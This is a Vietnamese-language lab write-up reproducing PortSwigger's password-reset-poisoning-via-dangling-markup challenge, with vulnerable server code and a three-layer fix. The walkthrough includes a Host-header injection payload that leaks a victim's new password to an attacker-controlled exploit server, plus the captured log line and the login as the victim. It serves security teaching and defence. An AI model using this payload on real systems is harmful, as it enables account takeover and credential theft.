# Password reset poisoning via dangling markup (Bản tiếng Việt)

Tái hiện white-box lab [Password reset poisoning via dangling markup](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup)
(PRACTITIONER) của PortSwigger Web Security Academy.

Lab là một blog mà luồng reset mật khẩu tin tưởng header `Host`. Mail reset chứa
**mật khẩu mới ngay trong body**, không phải token, và dịch vụ quét mail quốc
phòng sẽ vui vẻ mở mọi link — kể cả link do kẻ tấn công ghép từ chính mail của
nạn nhân.

## 1. TL;DR — chạy nhanh

```bash
docker compose up --build -d
# bản lỗi :6920   bản vá :6921   server tấn công + email client :6922
```

Chạy lại toàn bộ chuỗi exploit bằng một lệnh (cần các service đang chạy):

```bash
LAB_HOST=lab EXPLOIT_HOST=exploit:6922 SECURE_ORIGINS=http://localhost:6921 \
  py tests/verify_password_reset_poisoning.py
```

Kết quả mong đợi:

```
26 passed, 0 failed
RESULT: SOLVED
```

Transcript đầy đủ ở mức wire nằm trong
[`evidence/raw-verify-transcript.txt`](evidence/raw-verify-transcript.txt).

## 2. Thử thách

Hai lỗi độc lập phải khớp nhau:

1. **Kiểm tra `Host` không đầy đủ.** `POST /forgot-password` kiểm tra *hostname*
   theo allow-list nhưng chép nguyên *port* vào link reset.
   `Host: lab:arbitraryport` lọt — và cả
   `Host: lab:'<a href="//attacker/?` cũng lọt.
2. **Template mail không escape link.** Link reset được nội suy vào một `href`
   **nháy đơn**:

   ```html
   <p>Please <a href='{link}/login'>click here</a> to login with your
   new password: {password}</p>
   ```

   Gửi một dấu `'` là attribute đóng lại. Mọi thứ kẻ tấn công viết tiếp trở
   thành markup thật; nếu họ mở thêm `href="` mà không bao giờ đóng nháy, thì
   **phần còn lại của mail** — kể cả mật khẩu mới — bị nuốt vào giá trị
   attribute. Đó chính là dangling markup.

Email client của lab render body qua DOMPurify nên hộp thư nhìn có vẻ vô hại.
Chế độ "View raw" thì **không** sanitize — đó là chỗ kẻ tấn công xác nhận
injection. Việc exfil diễn ra tự động: lab mô phỏng dịch vụ quét mail đầu ra, và
scanner sẽ request mọi link nó tìm thấy.

## 3. Giải từng bước (bám sát solution chính thức)

### 3.1 Xem hình dạng của mail

Reset mật khẩu cho chính tài khoản `wiener` rồi đọc mail trong email client của
exploit server. Link là `<a href='http://<lab>/login'>` — một URL login bình
thường, không có token. Mật khẩu nằm trong body, sau `new password:`.

### 3.2 Xác nhận port được tin tưởng

```http
POST /forgot-password HTTP/1.1
Host: <lab>:arbitraryport
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener
```

`200`, và mail raw giờ là `<a href='http://<lab>:arbitraryport/login'>`. Một
*hostname* lạ vẫn bị `400` — chỉ port là không được kiểm tra.

### 3.3 Thoát khỏi attribute

```http
POST /forgot-password HTTP/1.1
Host: <lab>:'<a href="//<exploit>/>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener
```

Body raw trở thành:

```html
<p>Please <a href='http://<lab>:'<a href="//<exploit>/?/login'>click here</a>
to login with your new password: LEtmG1SxU9</p><p>Thanks,<br/>Support team</p>
```

`href="` thứ hai **không bao giờ được đóng**, nên parser cứ thế đọc tới hết tài
liệu. Mật khẩu giờ nằm trong URL của kẻ tấn công.

### 3.4 Để scanner làm nốt

Gửi lại đúng request đó với `username=carlos`. Dịch vụ quét mail mở link
dangling và rơi vào server của kẻ tấn công với mật khẩu nằm ngay trong request
line:

```
192.168.240.4  2026-11-20 02:25:40 +0000 "GET /?/login'>click+here</a>+to+login+with+your+new+password:+F-rqnIKblz</p><p>Thanks,<br/>Support+team</p><i>This+email+has+been+scanned+by+the+MacCarthy+Email+Security+service</i> HTTP/1.1"
```

Dấu cách bị encode thành `+` vì scanner phải giữ request line hợp lệ; còn lại —
nháy đơn, dấu `>`, mật khẩu — sống nguyên văn.

### 3.5 Chiếm tài khoản

```
POST /login    username=carlos&password=F-rqnIKblz
  -> 302 /my-account?id=carlos
GET /my-account -> "Your username is: carlos"
```

## 4. White-box: code lỗ hổng

`server.py`, hai hàm lỗi:

```python
def host_is_allowed(host):
    """VULN: validates the hostname but accepts *any* string as the port."""
    hostname, _port = split_host(host)
    return hostname.lower() in ALLOWED_HOSTNAMES


def base_url(host):
    """VULN: the port is pasted into the URL with no validation and no escaping."""
    hostname, port = split_host(host)
    scheme = os.environ.get('LAB_SCHEME', 'http')
    if port:
        return '%s://%s:%s' % (scheme, hostname, port)
    return '%s://%s' % (scheme, hostname)
```

và template nhận nó:

```python
RESET_TEMPLATE = (
    "<p>Hello!</p>"
    "<p>Please <a href='{link}/login'>click here</a> to login with your "
    "new password: {password}</p>"
    ...
)
```

`send_reset_email()` nội suy `link` mà không escape. Scanner là
`extract_urls()`, và chính regex không đòi nháy đóng làm dangling markup hoạt
động:

```python
HREF_DOUBLE = re.compile(r'href="([^"]*)', re.I)   # không cần nháy đóng
HREF_SINGLE = re.compile(r"href='([^']*)'", re.I)
```

`raw_get()` sau đó mở URL (cố tình sai chuẩn) đó bằng socket mức byte để dấu
cách và nháy sống sót, chỉ thay ` ` bằng `+`.

Mail client trong `exploit_server.py` mô phỏng đúng lab thật: các dòng inbox
render qua attribute `data-dirty` được sanitize bằng một bản DOMPurify giả cố
tình yếu, còn `/email?raw=N` trả `text/plain` **không** sanitize gì cả.

## 5. Cách khắc phục

Bản vá (`secure_server.py`) áp ba lớp phòng thủ độc lập — phá vỡ chuỗi chỉ cần
một lớp:

1. **Đừng bao giờ dùng `Host` để dựng URL.** Link reset lấy từ origin chuẩn
   trong cấu hình:

   ```python
   PUBLIC_ORIGIN = os.environ.get('PUBLIC_ORIGIN', 'http://127.0.0.1:6921')
   ```

2. **Có nhận host động thì phải validate.** Port phải là số trong khoảng hợp lệ,
   hostname phải khớp character class chặt:

   ```python
   HOSTNAME_RE = re.compile(r'^[A-Za-z0-9]([A-Za-z0-9.\-]{0,252})$')
   PORT_RE = re.compile(r'^[0-9]{1,5}$')
   ```

3. **Escape theo đúng context.** Link nằm trong attribute nháy đơn, nên:

   ```python
   link = html_mod.escape(base_url(host), quote=True)
   ```

Ngoài phạm vi lab, đây cũng là lý do vì sao token reset nên nằm trong path (chứ
không phải body), vì sao template mail phải escape mọi chỗ nội suy, và vì sao
`Host` nên là một entry trong allow-list chứ không phải chuỗi nối. Lưu ý: ngay
cả khi kiểm tra `Host` đúng thì cũng không cứu được — port mới là điểm injection,
còn template mới là sink thật.

## 6. Checklist học tập

- [ ] Vì sao `href` nháy đơn cần escape với `quote=True`?
- [ ] Điều gì làm markup trở thành "dangling", và vì sao không cần dấu `"` đóng?
- [ ] Vì sao bản lỗi chấp nhận `Host: lab:arbitraryport`?
- [ ] Vì sao hộp thư nhìn an toàn còn chế độ raw thì không?
- [ ] Vì sao scanner encode dấu cách nhưng giữ `'`, `>` và cả mật khẩu?
- [ ] Lớp vá nào trong ba lớp có thể chặn được cuộc tấn công một mình?
- [ ] Còn chỗ nào trong app mà `Host` không validate chạm tới sink tin cậy?

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Password reset poisoning via dangling markup](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup).*
